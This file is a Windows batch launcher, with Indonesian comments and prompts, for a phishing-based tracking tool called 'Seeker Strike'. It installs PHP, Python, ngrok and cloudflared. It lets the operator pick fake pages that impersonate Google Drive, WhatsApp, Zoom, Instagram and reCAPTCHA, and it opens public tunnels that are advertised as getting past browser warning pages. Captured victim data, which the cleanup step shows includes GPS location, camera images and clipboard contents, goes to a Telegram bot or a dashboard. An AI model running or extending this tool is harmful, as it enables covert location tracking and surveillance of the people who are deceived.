@echo off
title SEEKER STRIKE
setlocal enabledelayedexpansion

:: ========================
:: ANSI COLOR SETUP (Windows 10+)
:: ========================
for /f %%a in ('echo prompt $E ^| cmd') do set "ESC=%%a"
set "R=!ESC![31m"
set "G=!ESC![32m"
set "C=!ESC![36m"
set "Y=!ESC![33m"
set "W=!ESC![0m"
set "B=!ESC![1m"

cd /d "%~dp0"

:: ========================
:: CLEANUP OLD PROCESSES
:: ========================
echo Membersihkan proses lama...!W!
taskkill /F /IM php.exe /T >nul 2>&1
taskkill /F /IM ssh.exe /T >nul 2>&1
taskkill /F /IM ngrok.exe /T >nul 2>&1
taskkill /F /IM cloudflared.exe /T >nul 2>&1

for /f "tokens=5" %%a in ('netstat -aon ^| findstr :8080 ^| findstr LISTENING') do (
    taskkill /F /PID %%a >nul 2>&1
)

if exist "pid" del /q "pid" >nul 2>&1

:: ========================
:: AUTO-INSTALL REQUIREMENTS
:: ========================
echo.
echo !C!==========================================================!W!
echo !C!         MEMERIKSA DAN MENGINSTALL DEPENDENSI!W!
echo !C!==========================================================!W!
echo.

:: ========================
:: PHP
:: ========================
set "PHP_PATH="
:: Cari di PATH dulu
where php >nul 2>&1
if %errorlevel% equ 0 (
    for /f "tokens=*" %%i in ('where php') do set "PHP_PATH=%%~dpi"
    echo !G![OK] PHP sudah terinstall [!PHP_PATH!]!W!
) else (
    :: Cari di winget packages
    set "WINGET_PATH=%LOCALAPPDATA%\Microsoft\WinGet\Packages"
    if exist "!WINGET_PATH!" (
        for /d %%d in ("!WINGET_PATH!\PHP.PHP.*") do (
            if exist "%%d\php.exe" set "PHP_PATH=%%d\" & goto :php_found
        )
    )
    :: Cari di Program Files
    if exist "%ProgramFiles%\php\php.exe" set "PHP_PATH=%ProgramFiles%\php\" & goto :php_found
    if exist "%ProgramFiles(x86)%\php\php.exe" set "PHP_PATH=%ProgramFiles(x86)%\php\" & goto :php_found

    :: Gak ketemu dimana pun — auto-install
    echo !Y![!] PHP tidak ditemukan. Menginstall PHP 8.4...!W!
    winget install -e --id PHP.PHP.8.4 --accept-package-agreements --silent
    if !errorlevel! neq 0 (
        echo !R![!] Gagal install PHP. Install manual:
        echo     winget install -e --id PHP.PHP.8.4!W!
        pause
        exit /b 1
    )
    :: Cari ulang setelah install
    for /d %%d in ("!WINGET_PATH!\PHP.PHP.*") do (
        if exist "%%d\php.exe" set "PHP_PATH=%%d\" & goto :php_found
    )
    for /f "tokens=*" %%i in ('where php 2^>nul') do set "PHP_PATH=%%~dpi"
    :php_found
    if defined PHP_PATH (
        echo !G![OK] PHP 8.4 terinstall [!PHP_PATH!]!W!
    ) else (
        echo !R![!] PHP masih belum ketemu. Coba restart cmd.!W!
        pause
        exit /b 1
    )
)
if defined PHP_PATH set "PATH=%PATH%;%PHP_PATH%"

:: ========================
:: Python
:: ========================
set "PYTHON_CMD="
set "PYTHON_PATH="

where python >nul 2>&1
if %errorlevel% equ 0 (
    set "PYTHON_CMD=python"
    for /f "tokens=*" %%i in ('where python') do set "PYTHON_PATH=%%~dpi"
    echo !G![OK] Python sudah terinstall [!PYTHON_PATH!]!W!
) else (
    where python3 >nul 2>&1
    if !errorlevel! equ 0 (
        set "PYTHON_CMD=python3"
        for /f "tokens=*" %%i in ('where python3') do set "PYTHON_PATH=%%~dpi"
        echo !G![OK] Python sudah terinstall [!PYTHON_PATH!]!W!
    ) else (
        :: Cek di winget packages
        set "WINGET_PATH=%LOCALAPPDATA%\Microsoft\WinGet\Packages"
        if exist "!WINGET_PATH!" (
            for /d %%d in ("!WINGET_PATH!\Python.Python.*") do (
                if exist "%%d\python.exe" set "PYTHON_PATH=%%d\" & goto :python_found_path
            )
        )
        if exist "%ProgramFiles%\Python312\python.exe" set "PYTHON_PATH=%ProgramFiles%\Python312\" & goto :python_found_path
        if exist "%ProgramFiles%\Python313\python.exe" set "PYTHON_PATH=%ProgramFiles%\Python313\" & goto :python_found_path
        if exist "%LocalAppData%\Programs\Python\Python312\python.exe" set "PYTHON_PATH=%LocalAppData%\Programs\Python\Python312\" & goto :python_found_path
        if exist "%LocalAppData%\Programs\Python\Python313\python.exe" set "PYTHON_PATH=%LocalAppData%\Programs\Python\Python313\" & goto :python_found_path

        :: Gak ketemu — auto-install
        echo !Y![!] Python tidak ditemukan. Menginstall Python 3.12...!W!
        winget install -e --id Python.Python.3.12 --accept-package-agreements --silent
        if !errorlevel! neq 0 (
            echo !R![!] Gagal install Python. Install manual dari python.org!W!
            pause
            exit /b 1
        )
        for /d %%d in ("!WINGET_PATH!\Python.Python.*") do (
            if exist "%%d\python.exe" set "PYTHON_PATH=%%d\" & goto :python_found_path
        )
        for /f "tokens=*" %%i in ('where python 2^>nul') do set "PYTHON_PATH=%%~dpi"
        :python_found_path
        set "PYTHON_CMD=python"
        if defined PYTHON_PATH (
            echo !G![OK] Python 3.12 terinstall [!PYTHON_PATH!]!W!
        ) else (
            echo !R![!] Python masih belum ketemu. Coba restart cmd.!W!
            pause
            exit /b 1
        )
    )
)
if defined PYTHON_PATH set "PATH=%PATH%;%PYTHON_PATH%"

:: ========================
:: Python Modules
:: ========================
echo.
echo !Y![!] Memeriksa Python modules...!W!
%PYTHON_CMD% -m pip install requests packaging psutil --quiet
if %errorlevel% equ 0 (
    echo !G![OK] Python modules siap.!W!
) else (
    echo !R![!] Gagal install Python modules. Coba manual:
    echo     %PYTHON_CMD% -m pip install requests packaging psutil!W!
    pause
    exit /b 1
)

:: ========================
:: OpenSSH Client
:: ========================
where ssh >nul 2>&1
if %errorlevel% equ 0 (
    echo !G![OK] OpenSSH Client sudah terinstall.!W!
) else (
    echo !Y![!] OpenSSH Client belum terinstall. Menginstall...!W!
    winget install -e --id Microsoft.OpenSSH.Beta --accept-package-agreements --silent 2>nul
    if !errorlevel! neq 0 (
        dism /Online /Add-Capability /CapabilityName:OpenSSH.Client~~~~0.0.1.0 /Quiet /NoRestart 2>nul
    )
    :: Refresh PATH
    set "SSH_PATH="
    for /f "tokens=*" %%i in ('where ssh 2^>nul') do set "SSH_PATH=%%~dpi"
    if defined SSH_PATH (
        set "PATH=%PATH%;%SSH_PATH%"
        echo !G![OK] OpenSSH Client terinstall.!W!
    ) else (
        echo !Y![!] OpenSSH masih belum ketemu. Install manual:
        echo     Settings ^> Apps ^> Optional Features ^> OpenSSH Client!W!
    )
)

:: ========================
:: cloudflared
:: ========================
where cloudflared >nul 2>&1
if %errorlevel% equ 0 (
    echo !G![OK] cloudflared sudah terinstall.!W!
) else (
    echo !Y![!] cloudflared belum terinstall. Menginstall...!W!
    winget install -e --id Cloudflare.cloudflared --accept-package-agreements --silent
    if !errorlevel! neq 0 (
        echo !R![!] Gagal install cloudflared. Download manual:
        echo     https://developers.cloudflare.com/cloudflare-one/connections/connect-networks/downloads/!W!
    ) else (
        echo !G![OK] cloudflared terinstall.!W!
    )
)

:: ========================
:: ngrok
:: ========================
where ngrok >nul 2>&1
if %errorlevel% equ 0 (
    echo !G![OK] ngrok sudah terinstall.!W!
) else (
    echo !Y![!] ngrok belum terinstall. Mendownload...!W!
    set "NGROK_URL=https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-windows-amd64.zip"
    set "NGROK_ZIP=%TEMP%\ngrok.zip"
    powershell -Command "& {param($u,$z,$d) [Net.ServicePointManager]::SecurityProtocol='tls12'; try{Invoke-WebRequest -Uri $u -OutFile $z -UseBasicParsing -ErrorAction Stop; Expand-Archive -Path $z -DestinationPath $d -Force; Write-Output 'OK'}catch{Write-Output 'FAIL'}}" -ArgumentList "!NGROK_URL!", "!NGROK_ZIP!", "%~dp0"
    if exist "%~dp0ngrok.exe" (
        echo !G![OK] ngrok terinstall di direktori script.!W!
    ) else (
        echo !R![!] Gagal download ngrok. Coba manual:
        echo     https://ngrok.com/download!W!
    )
)

echo.
echo !G!==========================================================!W!
echo !G!            SEMUA DEPENDENSI SIAP!W!
echo !G!==========================================================!W!
timeout /t 2 >nul

:: ========================
:: DATABASE CLEANUP
:: ========================
cls
echo !C!==========================================================!W!
echo !C!                !G!SEEKER STRIKE!W!
echo !C!        OSINT + Social Engineering Tracker!W!
echo !C!==========================================================!W!
echo.
set /p "CLEAR_DB=Hapus riwayat database lama? [Y/N] (Default: N): "
if /i "!CLEAR_DB!"=="Y" (
    echo !Y!Membersihkan database dan logs...!W!
    type nul > "db\results.csv" 2>nul
    echo []> "db\results.json"
    echo var seeker_results = [];> "db\results.js"
    if exist "logs\*.info.json" del /q "logs\*.info.json" 2>nul
    if exist "logs\*.gps.json" del /q "logs\*.gps.json" 2>nul
    if exist "logs\*.camera.json" del /q "logs\*.camera.json" 2>nul
    if exist "logs\*.clipboard.json" del /q "logs\*.clipboard.json" 2>nul
    if exist "db\captures\*.jpg" del /q "db\captures\*.jpg" 2>nul
    echo !G!Database dibersihkan!!W!
    timeout /t 1 >nul
)

:: ========================
:: TELEGRAM BOT SETUP
:: ========================
set "TELEGRAM_VAL="
if exist ".env" (
    for /f "tokens=1,* delims==" %%a in ('findstr /b "TELEGRAM=" .env 2^>nul') do set "TELEGRAM_VAL=%%b"
)
if defined TELEGRAM_VAL set "TELEGRAM_VAL=!TELEGRAM_VAL: =!"
if defined TELEGRAM_VAL set "TELEGRAM_VAL=!TELEGRAM_VAL:"=!"

if not defined TELEGRAM_VAL (
    echo.
    echo !Y![ ? ] Mau isi bot token dan chat ID Telegram?!W!
    echo         !C!Format: bot_token:chat_id!W!
    echo         !C!Contoh: 1234567890:ABCdef...:123456789!W!
    set /p "INPUT_TG=Isi sekarang? (kosongkan = lewati): "
    if defined INPUT_TG (
        if not "!INPUT_TG!"=="" (
            set "TELEGRAM_VAL=!INPUT_TG!"
            setlocal disabledelayedexpansion
            powershell -Command "(Get-Content '.env') -replace '^TELEGRAM=.*', 'TELEGRAM=%INPUT_TG%' | Set-Content '.env'"
            setlocal enabledelayedexpansion
            echo.
            echo !G![ OK ] Token disimpan ke .env!W!
        )
    )
)

:: ========================
:: TEMPLATE MENU
:: ========================
cls
echo !C!==========================================================!W!
echo !C!            PILIH TEMPLATE!W!
echo !C!==========================================================!W!
echo.
echo  !G![0]!W! NearYou
echo  !G![1]!W! Google Drive
echo  !G![2]!W! WhatsApp
echo  !G![3]!W! WhatsApp Redirect
echo  !G![4]!W! Telegram
echo  !G![5]!W! Zoom
echo  !G![6]!W! Google ReCaptcha
echo  !G![7]!W! Custom OG Tags
echo  !G![8]!W! Instagram
echo  !G![9]!W! YouTube Age Verify
echo  !G![10]!W! E-commerce
echo  !G![11]!W! Package Delivery
echo.
set /p "TEMPLATE_CHOICE=Pilih template [0-11] (Default: 0): "
if "!TEMPLATE_CHOICE!"=="" set "TEMPLATE_CHOICE=0"
set "TEMPLATE_CHOICE=!TEMPLATE_CHOICE:"=!"
if "!TEMPLATE_CHOICE!"=="0" set "TEMPLATE_NAME=NearYou"
if "!TEMPLATE_CHOICE!"=="1" set "TEMPLATE_NAME=Google Drive"
if "!TEMPLATE_CHOICE!"=="2" set "TEMPLATE_NAME=WhatsApp"
if "!TEMPLATE_CHOICE!"=="3" set "TEMPLATE_NAME=WhatsApp Redirect"
if "!TEMPLATE_CHOICE!"=="4" set "TEMPLATE_NAME=Telegram"
if "!TEMPLATE_CHOICE!"=="5" set "TEMPLATE_NAME=Zoom"
if "!TEMPLATE_CHOICE!"=="6" set "TEMPLATE_NAME=Google ReCaptcha"
if "!TEMPLATE_CHOICE!"=="7" set "TEMPLATE_NAME=Custom OG Tags"
if "!TEMPLATE_CHOICE!"=="8" set "TEMPLATE_NAME=Instagram"
if "!TEMPLATE_CHOICE!"=="9" set "TEMPLATE_NAME=YouTube Age Verify"
if "!TEMPLATE_CHOICE!"=="10" set "TEMPLATE_NAME=E-commerce"
if "!TEMPLATE_CHOICE!"=="11" set "TEMPLATE_NAME=Package Delivery"
echo !G!Template: !TEMPLATE_NAME! [!TEMPLATE_CHOICE!]!W!
echo.

:: ========================
:: DATA DELIVERY METHOD
:: ========================
cls
echo !C!==========================================================!W!
echo !C!         METODE PENGIRIMAN DATA!W!
echo !C!==========================================================!W!
echo.
echo  !G![1]!W! Bot Telegram aja   !C!(notif via Telegram)!W!
echo  !G![2]!W! Dashboard aja      !C!(pantau via browser)!W!
echo  !G![3]!W! Keduanya           !C!(Telegram + Dashboard)!W!
echo.
set /p "SEND_METHOD=Pilih [1-3] (Default: 3): "
if "!SEND_METHOD!"=="" set "SEND_METHOD=3"

set "TG_FLAG="
set "NO_DASH_FLAG="

if "!SEND_METHOD!"=="1" (
    set "TG_FLAG=-tg !TELEGRAM_VAL!"
    set "NO_DASH_FLAG=--no-dashboard"
)
if "!SEND_METHOD!"=="3" (
    set "TG_FLAG=-tg !TELEGRAM_VAL!"
)

:: ========================
:: TUNNEL MENU
:: ========================
cls
echo !C!==========================================================!W!
echo !C!            PILIH METODE TUNNEL!W!
echo !C!==========================================================!W!
echo.
echo   !G![1]!W! SSH  localhost.run        !C!(no warning, tanpa install)!W!
echo   !G![2]!W! Cloudflare Tunnel         !C!(no warning, anonymous URL)!W!
echo   !G![3]!W! ngrok + CF Worker         !C!(auto bypass warning page)!W!
echo.
echo  !Y!NOTE: [2] Cloudflare Tunnel = paling recommended, no warning,!W!
echo  !Y!      URL random anonymous, tidak perlu CF Worker.!W!
echo  !Y!      [3] ngrok + CF Worker = fallback kalau cloudflared error.!W!
echo  !Y!      [1] SSH = paling simple, tapi kadang down.!W!
echo.
set /p "TUNNEL_CHOICE=Pilih [1-3] (Default: 2): "
if "!TUNNEL_CHOICE!"=="" set "TUNNEL_CHOICE=2"

if "!TUNNEL_CHOICE!"=="1" goto :tunnel_ssh
if "!TUNNEL_CHOICE!"=="2" goto :tunnel_cloudflare
if "!TUNNEL_CHOICE!"=="3" goto :tunnel_ngrok_cf
goto :tunnel_cloudflare

:: ========================
:: TUNNEL: SSH localhost.run
:: ========================
:tunnel_ssh
echo.
echo !G![1/2] Membuka tunnel ke localhost.run...!W!
start "Seeker Tunnel (SSH)" cmd /k "title localhost.run && echo Menghubungkan ke localhost.run... && echo ^(Tunggu link HTTPS muncul di sini^) && ssh -o StrictHostKeyChecking=no -R 80:127.0.0.1:8080 nokey@localhost.run"
goto :run_seeker

:: ========================
:: TUNNEL: Cloudflare Tunnel
:: ========================
:tunnel_cloudflare
echo.
echo !G![1/2] Membuka Cloudflare Tunnel...!W!

where cloudflared >nul 2>&1
if %errorlevel% neq 0 (
    echo !R![!] cloudflared tidak ditemukan.
    echo     Install: winget install Cloudflare.cloudflared!W!
    pause
    exit /b 1
)

start "Seeker Tunnel (Cloudflare)" cmd /k "title Cloudflare Tunnel && echo Menghubungkan ke Cloudflare Tunnel... && cloudflared tunnel --url http://127.0.0.1:8080"
goto :run_seeker

:: ========================
:: TUNNEL: ngrok + CF Worker
:: ========================
:tunnel_ngrok_cf
echo.
echo !G![1/2] Menjalankan ngrok + CF Worker setup...!W!
%PYTHON_CMD% cf_setup.py
if !errorlevel! neq 0 (
    echo !R![!] cf_setup.py exited with error. Cek log di atas.!W!
    pause
)
goto :run_seeker

:: ========================
:: RUN SEEKER
:: ========================
:run_seeker
cls
echo !C!==========================================================!W!
echo !C!            !G!SEEKER STRIKE!W!
echo !C!==========================================================!W!
echo.
echo !Y!PETUNJUK:!W!
echo   - Jendela tunnel ada di taskbar !C!(lihat judulnya)!W!
echo   - Tunggu URL tunnel muncul di jendela tunnel
echo   - Atau biarin auto-shorten dapetin URL nya
if "!SEND_METHOD!"=="2" echo   - Pantau data di dashboard !C!(otomatis terbuka)!W!
if "!SEND_METHOD!"=="1" echo   - Notifikasi via Telegram !C!(dashboard gak dibuka)!W!
if "!SEND_METHOD!"=="3" echo   - Telegram + Dashboard !C!(keduanya aktif)!W!
echo.
echo !G![2/2] Menjalankan Seeker Strike...!W!
echo.

set "EXTRA_FLAGS=--template !TEMPLATE_CHOICE! --skip-tunnel-menu"
if defined TG_FLAG set "EXTRA_FLAGS=!EXTRA_FLAGS! !TG_FLAG!"
if defined NO_DASH_FLAG set "EXTRA_FLAGS=!EXTRA_FLAGS! !NO_DASH_FLAG!"

%PYTHON_CMD% seeker.py !EXTRA_FLAGS!

echo.
pause
